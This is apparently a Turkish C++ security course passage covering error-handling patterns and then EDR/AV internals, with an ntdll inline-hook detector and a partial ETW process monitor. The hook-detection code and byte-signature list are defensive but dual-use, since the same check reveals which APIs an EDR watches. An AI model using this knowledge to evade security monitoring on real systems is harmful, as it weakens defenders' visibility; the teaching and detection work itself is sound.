    std::cout << "\n-- Gercek API Hatasi --" << std::endl;
    HANDLE h = CreateFileA("bu_dosya_yok.xyz", GENERIC_READ, 0, nullptr,
                            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD err = GetLastError();
        std::cout << "  CreateFile basarisiz!" << std::endl;
        std::cout << "  GetLastError() = " << err << std::endl;
        std::cout << "  Mesaj: " << Win32ErrorToString(err) << std::endl;
    }
    
    return 0;
}
```

---

## 23.3 — Exception Safety Guarantee Seviyeleri

### 🔬 Teknik Derinlik

C++'ta her fonksiyon 4 garanti seviyesinden birini sağlar:

```
Seviye              Garanti                         Nasıl Sağlanır
────────            ──────────────────────           ─────────────────────
1. No-throw         Exception ASLA fırlatılmaz       noexcept, swap, destructor
2. Strong (commit)  Ya tamamen başarılı ya hiç        Copy-and-swap idiom
3. Basic            Tutarlılık korunur, leak yok      RAII, invariant koruması
4. No guarantee     Her şey olabilir                  KÖTÜ — bunu yazma!
```

```cpp
// ═══ NO-THROW GUARANTEE ═══
// Destructor, swap, move constructor
class Buffer {
    uint8_t* data_;
    size_t size_;
public:
    ~Buffer() noexcept {
        delete[] data_;     // Destructor ASLA fırlatmamalı
    }
    
    void swap(Buffer& other) noexcept {
        std::swap(data_, other.data_);
        std::swap(size_, other.size_);
    }
    
    Buffer(Buffer&& other) noexcept  // Move = no-throw
        : data_(other.data_), size_(other.size_) {
        other.data_ = nullptr;
        other.size_ = 0;
    }
};

// ═══ STRONG GUARANTEE (Copy-and-Swap) ═══
Buffer& Buffer::operator=(const Buffer& other) {
    Buffer tmp(other);    // Kopya oluştur (bu fırlatabilir)
    swap(tmp);            // Swap (no-throw) ← commit noktası
    return *this;         // tmp destructor'da eski veriyi siler
    // Exception fırlatılırsa → tmp oluşmaz → *this değişmez ✓
}

// ═══ BASIC GUARANTEE (RAII) ═══
void ProcessFiles(const std::vector<std::string>& paths) {
    std::vector<std::unique_ptr<FileHandle>> handles;
    for (auto& path : paths) {
        handles.push_back(std::make_unique<FileHandle>(path)); // fırlatabilir
        // Exception → handles'daki tüm dosyalar otomatik kapanır (RAII)
        // Kısmen işlenmiş durumda kalabilir ama leak YOK
    }
}
```

> [!CAUTION] **Destructor'da ASLA exception fırlatma!**
> Stack unwinding sırasında destructor'dan exception fırlatılırsa `std::terminate()` çağrılır = anında crash. Destructor'lar implicitly `noexcept`'tir (C++11+).

---

## 23.4 — std::expected<T,E> ile Modern Error Handling (C++23)

### 🔬 Teknik Derinlik

`std::expected`, exception'ın dezavantajları (performans, kontrol akışı) ve return code'un dezavantajları (görmezden gelinme) arasında köprü kurar:

```cpp
// expected_demo.cpp
// Derleme: cl /EHsc /W4 /std:c++latest expected_demo.cpp
// Not: MSVC 19.34+ (VS 2022 17.4+) gerektirir

#include <expected>
#include <string>
#include <iostream>
#include <fstream>
#include <vector>
#include <system_error>
#include <format>       // C++20

// ═══ Hata tipi tanımla ═══
enum class FileError {
    NotFound,
    PermissionDenied,
    TooLarge,
    ParseError
};

std::string FileErrorToString(FileError e) {
    switch (e) {
        case FileError::NotFound:         return "Dosya bulunamadi";
        case FileError::PermissionDenied: return "Erisim reddedildi";
        case FileError::TooLarge:         return "Dosya cok buyuk";
        case FileError::ParseError:       return "Parse hatasi";
    }
    return "Bilinmeyen hata";
}

// ═══ expected döndüren fonksiyonlar ═══
std::expected<std::string, FileError> ReadConfig(const std::string& path) {
    std::ifstream file(path);
    if (!file.is_open())
        return std::unexpected(FileError::NotFound);  // Hata dön
    
    std::string content((std::istreambuf_iterator<char>(file)),
                         std::istreambuf_iterator<char>());
    
    if (content.size() > 1024 * 1024)
        return std::unexpected(FileError::TooLarge);
    
    return content;  // Başarılı: değer dön
}

struct Config {
    std::string name;
    int version;
};

std::expected<Config, FileError> ParseConfig(const std::string& raw) {
    // Basit parse
    if (raw.empty())
        return std::unexpected(FileError::ParseError);
    
    return Config{.name = "MiniEDR", .version = 1};
}

// ═══ Zincirleme (monadic operations, C++23) ═══
void Demo() {
    std::cout << "=== std::expected Demo ===" << std::endl;
    
    // Basit kullanım
    auto result = ReadConfig("config.txt");
    if (result) {
        std::cout << "  Icerik: " << result->substr(0, 50) << "..." << std::endl;
    } else {
        std::cout << "  Hata: " << FileErrorToString(result.error()) << std::endl;
    }
    
    // value_or ile varsayılan değer
    std::string content = ReadConfig("config.txt").value_or("default_config");
    std::cout << "  value_or: " << content.substr(0, 30) << std::endl;
    
    // Zincirleme: and_then (C++23 monadic)
    auto config = ReadConfig("config.txt")
        .and_then([](const std::string& raw) { return ParseConfig(raw); });
    
    if (config) {
        std::cout << "  Config: " << config->name << " v" << config->version << std::endl;
    } else {
        std::cout << "  Pipeline hatasi: " << FileErrorToString(config.error()) << std::endl;
    }
}

int main() {
    Demo();
    
    // C++23 olmayan derleyiciler için alternatif:
    std::cout << "\n-- C++17 Alternatif: Result<T,E> --" << std::endl;
    std::cout << "  std::variant<T, Error> veya kendi Result sinifini yaz" << std::endl;
    std::cout << "  Rust'taki Result<T,E> ile ayni mantik" << std::endl;
    
    return 0;
}
```

---

## 23.5 — Defensive Programming: Assert, Contract, Invariant

### 🔬 Teknik Derinlik

```cpp
// defensive.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /DNDEBUG defensive.cpp  (release: assert devre dışı)
//          cl /EHsc /W4 /std:c++17 defensive.cpp             (debug: assert aktif)

#include <Windows.h>
#include <iostream>
#include <cassert>
#include <stdexcept>
#include <string>
#include <vector>
#include <source_location>  // C++20

// ═══ 1. ASSERTION — Debug-only kontrol ═══
// Release'de SIFIR maliyet (#define NDEBUG → assert = void)

void ProcessBuffer(const uint8_t* data, size_t size) {
    // Precondition: data null olamaz, size > 0 olmalı
    assert(data != nullptr && "ProcessBuffer: data null olamaz!");
    assert(size > 0 && "ProcessBuffer: size 0 olamaz!");
    assert(size <= 1024 * 1024 && "ProcessBuffer: 1MB limitini aştı!");
    
    // İş mantığı...
}

// ═══ 2. PRODUCTION ASSERT — Release'de de çalışır ═══
// assert yerine kendi makronuzu yazın (production'da crash raporu üretsin)

#define EDR_VERIFY(condition, msg) \
    do { \
        if (!(condition)) { \
            std::cerr << "[FATAL] " << __FILE__ << ":" << __LINE__ \
                      << " → " << msg << std::endl; \
            __debugbreak();  /* Debugger varsa breakpoint */ \
            std::terminate(); \
        } \
    } while(0)

// ═══ 3. PRECONDITION / POSTCONDITION PATTERN ═══

class RingBuffer {
    std::vector<uint8_t> buffer_;
    size_t head_ = 0, tail_ = 0, count_ = 0;
    
    // Class invariant: her metod çağrısı sonunda bu doğru olmalı
    bool CheckInvariant() const {
        return count_ <= buffer_.size()
            && head_ < buffer_.size()
            && tail_ < buffer_.size();
    }
    
public:
    explicit RingBuffer(size_t capacity) : buffer_(capacity) {
        assert(capacity > 0);
        assert(CheckInvariant());  // Postcondition
    }
    
    void Push(uint8_t value) {
        assert(!IsFull() && "Push: buffer dolu!");  // Precondition
        
        buffer_[tail_] = value;
        tail_ = (tail_ + 1) % buffer_.size();
        count_++;
        
        assert(CheckInvariant());  // Postcondition
    }
    
    uint8_t Pop() {
        assert(!IsEmpty() && "Pop: buffer bos!");  // Precondition
        
        uint8_t val = buffer_[head_];
        head_ = (head_ + 1) % buffer_.size();
        count_--;
        
        assert(CheckInvariant());  // Postcondition
        return val;
    }
    
    bool IsFull() const { return count_ == buffer_.size(); }
    bool IsEmpty() const { return count_ == 0; }
    size_t Size() const { return count_; }
};

// ═══ 4. std::source_location ile zengin hata bilgisi (C++20) ═══

void LogError(const std::string& msg,
              const std::source_location loc = std::source_location::current()) {
    std::cerr << "[ERROR] " << loc.file_name() << ":" << loc.line()
              << " (" << loc.function_name() << ") → " << msg << std::endl;
}

int main() {
    std::cout << "=== Defensive Programming ===" << std::endl;
    
    // Assert demo
    uint8_t data[] = {1, 2, 3};
    ProcessBuffer(data, sizeof(data));
    std::cout << "  Assert gecti ✓" << std::endl;
    
    // RingBuffer invariant demo
    RingBuffer rb(4);
    rb.Push(10); rb.Push(20); rb.Push(30);
    std::cout << "  RingBuffer size: " << rb.Size() << std::endl;
    std::cout << "  Pop: " << (int)rb.Pop() << std::endl;
    std::cout << "  Invariant korundu ✓" << std::endl;
    
    // source_location
    LogError("Test hatasi mesaji");
    
    // EDR_VERIFY demo (yorum kaldırırsan crash eder)
    // EDR_VERIFY(false, "Bu mesaj crash raporunda gorunur");
    
    // Defensive programming kuralları
    std::cout << "\n-- Kurallar --" << std::endl;
    std::cout << "  1. assert(): DEBUG builds icin, NDEBUG ile devre disi" << std::endl;
    std::cout << "  2. EDR_VERIFY(): Production icin, crash raporu uretir" << std::endl;
    std::cout << "  3. Precondition: Fonksiyon girisinde parametreleri dogrula" << std::endl;
    std::cout << "  4. Postcondition: Fonksiyon cikisinda sonucu dogrula" << std::endl;
    std::cout << "  5. Class invariant: Her metod sonunda tutarlilik kontrol et" << std::endl;
    
    return 0;
}
```

---

## 23.6 — Production Error Handling Pattern'leri

### 🔬 Windows API Wrapper ile Error Chain

```cpp
// error_chain.cpp
// Derleme: cl /EHsc /W4 /std:c++17 error_chain.cpp

#include <Windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <optional>
#include <variant>
#include <functional>

// ═══ Result<T, E> Pattern (C++17, std::expected yoksa) ═══
template<typename T, typename E = std::string>
class Result {
    std::variant<T, E> data_;
    bool ok_;
public:
    // Başarılı sonuç
    static Result Ok(T value) { 
        Result r; r.data_ = std::move(value); r.ok_ = true; return r; 
    }
    // Hata sonucu
    static Result Err(E error) { 
        Result r; r.data_ = std::move(error); r.ok_ = false; return r; 
    }
    
    bool IsOk()  const { return ok_; }
    bool IsErr() const { return !ok_; }
    
    const T& Value() const { return std::get<T>(data_); }
    T&       Value()       { return std::get<T>(data_); }
    const E& Error() const { return std::get<E>(data_); }
    
    // value_or
    T ValueOr(T default_val) const {
        return ok_ ? std::get<T>(data_) : std::move(default_val);
    }
    
    // Monadic: and_then
    template<typename F>
    auto AndThen(F&& func) -> decltype(func(std::declval<T>())) {
        using RetType = decltype(func(std::declval<T>()));
        if (ok_) return func(std::get<T>(data_));
        return RetType::Err(std::get<E>(data_));
    }
    
    explicit operator bool() const { return ok_; }
};

// ═══ Windows API'yi Result ile sarma ═══
Result<std::string> ReadRegistryString(const char* subKey, const char* valueName) {
    HKEY hKey;
    LONG res = RegOpenKeyExA(HKEY_LOCAL_MACHINE, subKey, 0, KEY_READ, &hKey);
    if (res != ERROR_SUCCESS)
        return Result<std::string>::Err("RegOpenKeyExA failed: " + std::to_string(res));
    
    char buffer[512] = {};
    DWORD size = sizeof(buffer), type;
    res = RegQueryValueExA(hKey, valueName, nullptr, &type,
                            reinterpret_cast<LPBYTE>(buffer), &size);
    RegCloseKey(hKey);
    
    if (res != ERROR_SUCCESS)
        return Result<std::string>::Err("RegQueryValueExA failed: " + std::to_string(res));
    if (type != REG_SZ)
        return Result<std::string>::Err("Unexpected type: " + std::to_string(type));
    
    return Result<std::string>::Ok(std::string(buffer));
}

int main() {
    std::cout << "=== Result<T,E> Pattern ===" << std::endl;
    
    // Basit kullanım
    auto os = ReadRegistryString(
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "ProductName");
    
    if (os) {
        std::cout << "  OS: " << os.Value() << std::endl;
    } else {
        std::cout << "  Hata: " << os.Error() << std::endl;
    }
    
    // value_or
    std::string build = ReadRegistryString(
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuild")
        .ValueOr("(bilinmiyor)");
    std::cout << "  Build: " << build << std::endl;
    
    // Zincirleme
    auto result = ReadRegistryString(
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "ProductName")
        .AndThen([](const std::string& name) -> Result<std::string> {
            if (name.find("Windows") != std::string::npos)
                return Result<std::string>::Ok("Windows tespit edildi: " + name);
            return Result<std::string>::Err("Beklenmedik OS");
        });
    
    if (result) {
        std::cout << "  Chain: " << result.Value() << std::endl;
    }
    
    return 0;
}
```

---

## 23.7 — Bölüm Özet Tablosu

| Kavram | Strateji | Ne Zaman |
|--------|----------|----------|
| Return code | NTSTATUS, BOOL+GetLastError | C API, kernel, performans-kritik |
| Exception | try/catch, RAII ile cleanup | IO hatası, nadir hata, recovery lazım |
| `std::expected` | Hata + değer tek pakette | Modern C++23, sık olabilecek hatalar |
| `Result<T,E>` | C++17 alternatif (variant) | C++23 yoksa, fonksiyonel stil |
| assert | Debug-only kontrol | Precondition, postcondition, invariant |
| EDR_VERIFY | Production assert | Crash raporu gereken kritik kontrol |
| RAII | Destructor'da cleanup | HER ZAMAN — exception safety temeli |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Safe Windows API Wrapper Library" (Orta)
En az 10 Windows API fonksiyonunu `Result<T, WinError>` ile sarmalayan bir header-only kütüphane yaz:
- `SafeCreateFile`, `SafeReadFile`, `SafeRegOpenKey`, `SafeVirtualAlloc`...
- `WinError` struct: error code + FormatMessage mesajı + source_location
- Zincirleme (`AndThen`) ile kullanılabilir olmalı

### Ödev 2: "Error Audit Trail" (İleri)
Bir hata oluştuğunda tüm call chain boyunca hata bağlamını taşıyan error system yaz:
- Her katman hataya kendi bağlamını ekler (error wrapping)
- `std::source_location` ile dosya:satır bilgisi otomatik eklenir
- Son hatada tüm zincir yazdırılır: `ReadConfig → ParseLine → InvalidSyntax at config.txt:42`

### Ödev 3: "Resilient Service Monitor" (İleri)
Her hata durumunda farklı strateji uygulayan dayanıklı bir servis izleme aracı yaz:
- 5 kritik Windows servisini (Windefend, wuauserv, BITS, EventLog, CryptSvc) izle
- Servis durmazsa → `Result::Ok` + "sağlıklı"
- Servis durursa → 3 kez yeniden başlatma denemesi (exponential backoff: 1s, 3s, 9s)
- 3 deneme başarısızsa → hatayı `Result::Err` ile taşı + JSON log'a yaz
- Tüm IO ve API hataları `SafeCreateFile`/`SafeReadFile` wrapper'ları ile yönetilmeli
- **Hiçbir yerde** naked `try/catch(...)` kullanma — her exception tipi spesifik yakalanmalı

---

*Sonraki Bölüm: **Bölüm 24 — EDR & AV Mimarisi: Hook'lar, Callback'ler, ETW ve Tespit Mekanizmaları***



# BÖLÜM 24: EDR & AV Mimarisi — Hook'lar, Callback'ler, ETW ve Tespit Mekanizmaları

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir saldırganı durdurmak istiyorsan, önce onun ne göreceğini bilmelisin. Bir savunmayı atlatmak istiyorsan, önce onun nasıl baktığını bilmelisin."*

---

## 24.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 11 (IAT/EAT), 12 (Process/Thread), 13 (NTAPI/Syscall), 14 (Virtual Memory)

- EDR/AV ürünlerinin **mimari katmanlarını** ve her katmanın ne gördüğünü
- **User-mode hooking**: IAT hook, inline hook, trampoline — mekanizma ve tespit
- **Kernel callback'ler**: PsSetCreateProcessNotifyRoutine, ObRegisterCallbacks
- **ETW (Event Tracing for Windows)**: Kernel-mode event'leri user-mode'dan dinleme
- **AMSI (Antimalware Scan Interface)**: Script ve bellek tarama
- Her tespit mekanizmasının **kör noktalarını** ve saldırganların bunları nasıl kullandığını
- Kendi mini hook detector ve ETW consumer aracınızı yazacaksınız

> [!NOTE] **Modern C++ Disiplini**
> Bu bölümdeki tüm handle'lar RAII wrapper ile yönetilir. Raw handle kullanımı sadece mekanizmayı görselleştirmek içindir. Production kodunda Bölüm 8/19'daki wrapper'ları kullanın.

> [!IMPORTANT] **Etik Not**
> Bu bölüm hem saldırı hem savunma perspektifini kapsar. Amaç: savunma mekanizmalarını anlayarak daha iyi güvenlik araçları geliştirmek. Tüm teknikler kontrollü lab ortamında test edilmelidir.

---

## 24.1 — EDR/AV Mimari Genel Bakış

### 🏘️ Köylü Mantığı

Bir hapishanenin güvenlik sistemi düşünün:
- **Kapı kontrol (User-mode hook):** Her kapıda kimlik soruluyor — ama sahte kimlik yapılabilir
- **Kamera (ETW):** Her hareketi kaydeden kamera — ama kör nokta bulunabilir
- **Gardiyan (Kernel callback):** İçeride nöbet tutan gardiyan — rüşvet verilemez (ama uyutulabilir)
- **Müdür (Kernel driver):** Tüm yetkiye sahip — ama müdürü kandırabilirsen her şeyi yapabilirsin

### 🔬 Teknik Derinlik

```
Modern EDR Mimarisi (CrowdStrike, SentinelOne, Microsoft Defender):

User-Mode Katmanı:
┌─────────────────────────────────────────────────────────┐
│  Target Process (notepad.exe, powershell.exe, ...)      │
│  ┌───────────────────────────────────────────────────┐  │
│  │  ntdll.dll (HOOKED)                               │  │
│  │  ┌─────────────────────────────────────────────┐  │  │
│  │  │ NtCreateFile  → JMP EDR_Hook_NtCreateFile  │  │  │
│  │  │ NtOpenProcess → JMP EDR_Hook_NtOpenProcess  │  │  │
│  │  │ NtWriteVirtualMemory → JMP EDR_Hook_...     │  │  │
│  │  └─────────────────────────────────────────────┘  │  │
│  └───────────────────────────────────────────────────┘  │
│                         │                                │
│  ┌──────────────────────┼────────────────────────────┐  │
│  │  EDR Agent DLL (inject edilmiş)                    │  │
│  │  - Hook handler'lar                                │  │
│  │  - Davranış analizi                                │  │
│  │  - AMSI provider                                   │  │
│  └──────────────────────┼────────────────────────────┘  │
└─────────────────────────┼────────────────────────────────┘
                          │ (pipe, shared memory, ETW)
Kernel-Mode Katmanı:      │
┌─────────────────────────┼────────────────────────────────┐
│  EDR Kernel Driver (.sys)                                │
│  ┌───────────────────────────────────────────────────┐  │
│  │ PsSetCreateProcessNotifyRoutineEx  → Yeni process │  │
│  │ PsSetCreateThreadNotifyRoutine     → Yeni thread  │  │
│  │ PsSetLoadImageNotifyRoutine        → DLL yükleme  │  │
│  │ ObRegisterCallbacks                → Handle filtre │  │
│  │ CmRegisterCallbackEx              → Registry       │  │
│  │ FltRegisterFilter (Minifilter)    → Dosya IO       │  │
│  └───────────────────────────────────────────────────┘  │
│                                                          │
│  ┌───────────────────────────────────────────────────┐  │
│  │ ETW Provider (Microsoft-Windows-Kernel-*)         │  │
│  │  - Process, Thread, Image, Network, File events   │  │
│  └───────────────────────────────────────────────────┘  │
└──────────────────────────────────────────────────────────┘
```

---

## 24.2 — User-Mode Hooking Mekanizmaları

### 🔬 IAT Hooking

IAT (Import Address Table) hook, bir process'in import tablosundaki fonksiyon adresini değiştirerek çağrıları yönlendirir.

```
Orijinal:
  Process → IAT["NtCreateFile"] → ntdll!NtCreateFile (0x7FFE1234)

Hooked:
  Process → IAT["NtCreateFile"] → EDR_DLL!HookNtCreateFile (0x7FFF5678)
                                        │
                                        ├→ Parametreleri logla
                                        ├→ Tehditlilik analizi
                                        └→ Orijinal ntdll!NtCreateFile'ı çağır
```

### 🔬 Inline Hooking (Detour)

Fonksiyonun **ilk birkaç byte'ını** JMP talimatıyla değiştirerek hook'a yönlendirir:

```
Orijinal NtCreateFile (ntdll):
  4C 8B D1          mov r10, rcx
  B8 55 00 00 00    mov eax, 0x55       ; syscall number
  0F 05             syscall
  C3                ret

Hooked NtCreateFile:
  E9 XX XX XX XX    jmp EDR_Hook        ; 5 byte JMP (relative)
  00 00 00          (üzerine yazılan byte'ların artığı)
  0F 05             syscall             (ezilmemiş kısım)
  C3                ret

EDR Hook Fonksiyonu:
  → Parametreleri kaydet
  → Analiz yap
  → Trampoline çağır (orijinal ilk byte'ları + JMP geri)
```

**Trampoline:**
```
Trampoline (ayrı bellekte):
  4C 8B D1          mov r10, rcx        ; Orijinal ezilmiş byte'lar
  B8 55 00 00 00    mov eax, 0x55
  E9 XX XX XX XX    jmp NtCreateFile+8  ; Hook'tan sonraki adımdan devam
```

### 📌 Mini Örnek: Inline Hook Detector

```cpp
// hook_detector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 hook_detector.cpp

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <vector>
#include <cstdint>

// RAII Handle (Bölüm 8'den)
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = INVALID_HANDLE_VALUE) : h_(h) {}
    ~WinHandle() { if (h_ != INVALID_HANDLE_VALUE && h_) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ != INVALID_HANDLE_VALUE && h_ != nullptr; }
};

struct HookCheck {
    std::string funcName;
    uintptr_t   address;
    uint8_t     bytes[16];
    bool        hooked;
    std::string hookType;
};

// Ntdll fonksiyonunun ilk byte'larını kontrol et
HookCheck CheckFunction(HMODULE hNtdll, const char* funcName) {
    HookCheck result = {};
    result.funcName = funcName;
    
    auto* func = reinterpret_cast<uint8_t*>(GetProcAddress(hNtdll, funcName));
    if (!func) {
        result.hookType = "NOT_FOUND";
        return result;
    }
    
    result.address = reinterpret_cast<uintptr_t>(func);
    memcpy(result.bytes, func, 16);
    
    // Hook tespiti:
    // 1. E9 XX XX XX XX = JMP rel32 (inline hook)
    if (func[0] == 0xE9) {
        result.hooked = true;
        result.hookType = "JMP_REL32 (inline hook)";
        return result;
    }
    
    // 2. FF 25 XX XX XX XX = JMP [rip+offset] (indirect jump)
    if (func[0] == 0xFF && func[1] == 0x25) {
        result.hooked = true;
        result.hookType = "JMP_INDIRECT (trampoline)";
        return result;
    }
    
    // 3. 48 B8 XX... FF E0 = MOV RAX, addr; JMP RAX
    if (func[0] == 0x48 && func[1] == 0xB8) {
        result.hooked = true;
        result.hookType = "MOV_RAX_JMP (absolute hook)";
        return result;
    }
    
    // 4. Normal syscall stub kontrolü
    // Beklenen: 4C 8B D1 (mov r10, rcx), B8 XX 00 00 00 (mov eax, syscall#)
    if (func[0] == 0x4C && func[1] == 0x8B && func[2] == 0xD1 &&
        func[3] == 0xB8) {
        result.hooked = false;
        result.hookType = "CLEAN (normal syscall stub)";
    } else {
        result.hooked = true;
        result.hookType = "MODIFIED (unknown patch)";
    }
    
    return result;
}

int main() {
    std::cout << "=== Ntdll Inline Hook Detector ===" << std::endl;
    
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        std::cerr << "  ntdll.dll bulunamadi!" << std::endl;
        return 1;
    }
    
    std::cout << "  ntdll base: 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(hNtdll) << std::dec << std::endl;
    
    // Kritik NT fonksiyonlarını kontrol et
    std::vector<const char*> functions = {
        "NtCreateFile",
        "NtOpenProcess",
        "NtAllocateVirtualMemory",
        "NtWriteVirtualMemory",
        "NtCreateThreadEx",
        "NtProtectVirtualMemory",
        "NtMapViewOfSection",
        "NtQueueApcThread",
        "NtSetContextThread",
        "NtResumeThread",
        "NtCreateSection",
        "NtUnmapViewOfSection"
    };
    
    int hookCount = 0;
    std::cout << "\n-- Fonksiyon Kontrolu --" << std::endl;
    
    for (auto* name : functions) {
        auto check = CheckFunction(hNtdll, name);
        
        std::cout << "  " << std::left << std::setw(30) << check.funcName;
        
        if (check.hooked) {
            std::cout << " [HOOKED] " << check.hookType;
            hookCount++;
        } else {
            std::cout << " [CLEAN]  " << check.hookType;
        }
        std::cout << std::endl;
        
        // İlk 8 byte'ı göster
        std::cout << "    Bytes: ";
        for (int i = 0; i < 8; i++) {
            std::cout << std::hex << std::setfill('0') << std::setw(2)
                      << (int)check.bytes[i] << " ";
        }
        std::cout << std::dec << std::setfill(' ') << std::endl;
    }
    
    std::cout << "\n-- Sonuc --" << std::endl;
    std::cout << "  Kontrol edilen: " << functions.size() << " fonksiyon" << std::endl;
    std::cout << "  Hook tespit   : " << hookCount << std::endl;
    
    if (hookCount > 0) {
        std::cout << "  [!] EDR/AV hook'lari tespit edildi!" << std::endl;
        std::cout << "  [!] Bu sistemde user-mode hooking aktif." << std::endl;
    } else {
        std::cout << "  [+] Tum fonksiyonlar temiz (hook yok)." << std::endl;
    }

    // Savunma perspektifi
    std::cout << "\n-- Savunma: Hook'larinizi Nasil Korursunuz --" << std::endl;
    std::cout << "  1. Kernel callback + ETW ile hook bypass tespiti" << std::endl;
    std::cout << "  2. ntdll'in diskteki kopyasiyla karsilastirma" << std::endl;
    std::cout << "  3. Syscall numarasi kontrolu (beklenen vs gercek)" << std::endl;
    
    return 0;
}
```

> [!CAUTION] **UB Tehlikesi: Fonksiyon Byte'larını Okurken**
> `GetProcAddress` sonucu geçerli bir adres döndürse bile, fonksiyonun byte'larını doğrudan pointer ile okumak uygulamaya özeldir. Derleyici bu pointer'ın "fonksiyon kodu" gösterdiğini bilmez — `memcpy` ile okuyun, doğrudan cast etmeyin.

---

## 24.3 — ETW (Event Tracing for Windows)

### 🔬 Teknik Derinlik

ETW, Windows kernel'inin en güçlü telemetri sistemidir. User-mode'dan kernel event'lerini dinlemenizi sağlar — kernel driver yazmadan!

```
ETW Mimarisi:

Provider (event üretici)          Consumer (event dinleyici)
├─ Kernel provider                ├─ EDR Agent
│  (process, thread, image,       ├─ Performance Monitor
│   network, file, registry)      ├─ Event Viewer
├─ User-mode provider             └─ Sizin aracınız!
│  (.NET, PowerShell, AMSI)
└─ Manifest-based provider
   (3rd party uygulamalar)

         ↓ (ETW Session) ↓
    ┌──────────────────────┐
    │   ETW Controller     │  ← StartTrace, EnableTrace
    │   (Session Manager)  │
    └──────────────────────┘
         ↓ (buffers) ↓
    ┌──────────────────────┐
    │   Event Processing   │  ← ProcessTrace callback
    └──────────────────────┘
```

**Güvenlik açısından kritik ETW Provider'lar:**

| Provider | GUID | Ne İzler |
|----------|------|----------|
| Microsoft-Windows-Kernel-Process | {22FB2CD6-...} | Process oluşturma/sonlanma |
| Microsoft-Windows-Kernel-File | {EDD08927-...} | Dosya IO |
| Microsoft-Windows-Kernel-Network | {7DD42A49-...} | TCP/UDP bağlantıları |
| Microsoft-Windows-Threat-Intelligence | {F4E1897A-...} | Bellek injection tespiti |
| Microsoft-Windows-PowerShell | {A0C1853B-...} | PowerShell komutları |
| Microsoft-Antimalware-Scan-Interface | {2A576B87-...} | AMSI tarama sonuçları |

### 📌 Mini Örnek: Basit ETW Process Monitor

```cpp
// etw_process_monitor.cpp
// Derleme: cl /EHsc /W4 /std:c++17 etw_process_monitor.cpp Advapi32.lib tdh.lib
// Çalıştırma: Yönetici olarak çalıştırılmalı (ETW admin yetkisi ister)

#include <Windows.h>
#include <evntrace.h>
#include <evntcons.h>
#include <tdh.h>
#include <iostream>
#include <string>
#include <atomic>
#include <iomanip>
#include <ctime>

#pragma comment(lib, "Advapi32.lib")
#pragma comment(lib, "tdh.lib")

// Microsoft-Windows-Kernel-Process provider GUID
static const GUID ProcessProviderGuid = 
    {0x22FB2CD6, 0x0E7B, 0x422B, {0xA0, 0xC7, 0x2F, 0xAD, 0x1F, 0xD0, 0xE7, 0x16}};

static std::atomic<bool> g_running{true};

// ETW event callback
void WINAPI EventRecordCallback(PEVENT_RECORD pEvent) {
    if (!pEvent) return;
    
    // Event ID 1 = Process Start, Event ID 2 = Process Stop
    USHORT eventId = pEvent->EventHeader.EventDescriptor.Id;
    
    if (eventId == 1 || eventId == 2) {
        DWORD pid = pEvent->EventHeader.ProcessId;
        
        FILETIME ft;
        ft.dwLowDateTime  = pEvent->EventHeader.TimeStamp.LowPart;
        ft.dwHighDateTime  = pEvent->EventHeader.TimeStamp.HighPart;
        
        SYSTEMTIME st;
        FileTimeToSystemTime(&ft, &st);
        
        std::cout << "  [" << std::setfill('0')
                  << std::setw(2) << st.wHour << ":"
                  << std::setw(2) << st.wMinute << ":"
                  << std::setw(2) << st.wSecond << "] "
                  << (eventId == 1 ? "[START]" : "[STOP ]")
                  << " PID=" << pid;
        
        // UserData'dan process adını çıkar (varsa)
        if (pEvent->UserDataLength > 0) {
            // Basitleştirilmiş — gerçek parse TDH ile yapılır
            std::cout << " (data_len=" << pEvent->UserDataLength << ")";
        }
        
        std::cout << std::setfill(' ') << std::endl;
    }
}

BOOL WINAPI BufferCallback(PEVENT_TRACE_LOGFILEW pLog) {
    return g_running ? TRUE : FALSE;
}

int main() {
    std::cout << "=== ETW Process Monitor ===" << std::endl;
    std::cout << "  (Yonetici olarak calistirilmali)" << std::endl;
    std::cout << "  Ctrl+C ile durdur" << std::endl;
    
    // ── 1. ETW Session oluştur ──
    const wchar_t* sessionName = L"MiniEDR_ProcessMonitor";
    
    // Session properties buffer
    size_t bufSize = sizeof(EVENT_TRACE_PROPERTIES) + 
                      (wcslen(sessionName) + 1) * sizeof(wchar_t);
    auto propsBuf = std::make_unique<uint8_t[]>(bufSize);
    auto* props = reinterpret_cast<EVENT_TRACE_PROPERTIES*>(propsBuf.get());
    
    ZeroMemory(props, bufSize);
    props->Wnode.BufferSize = static_cast<ULONG>(bufSize);
    props->Wnode.Flags = WNODE_FLAG_TRACED_GUID;
    props->Wnode.ClientContext = 1;  // QPC timestamp
    props->LogFileMode = EVENT_TRACE_REAL_TIME_MODE;
    props->LoggerNameOffset = sizeof(EVENT_TRACE_PROPERTIES);
    
    // Eski session'ı temizle (varsa)
    TRACEHANDLE hSession = 0;
    ControlTraceW(0, sessionName, props, EVENT_TRACE_CONTROL_STOP);
    
    // Yeni session başlat
    ULONG status = StartTraceW(&hSession, sessionName, props);
    if (status != ERROR_SUCCESS) {
        std::cerr << "  StartTrace basarisiz: " << status << std::endl;
        std::cerr << "  (Yonetici olarak calistirin)" << std::endl;
        return 1;
    }
    std::cout << "  Session baslatildi ✓" << std::endl;
    
    // ── 2. Provider'ı etkinleştir ──
    status = EnableTraceEx2(hSession, &ProcessProviderGuid,
                             EVENT_CONTROL_CODE_ENABLE_PROVIDER,
                             TRACE_LEVEL_INFORMATION, 0x10, 0, 0, nullptr);
    if (status != ERROR_SUCCESS) {
        std::cerr << "  EnableTrace basarisiz: " << status << std::endl;
    } else {
        std::cout << "  Process provider etkin ✓" << std::endl;
    }
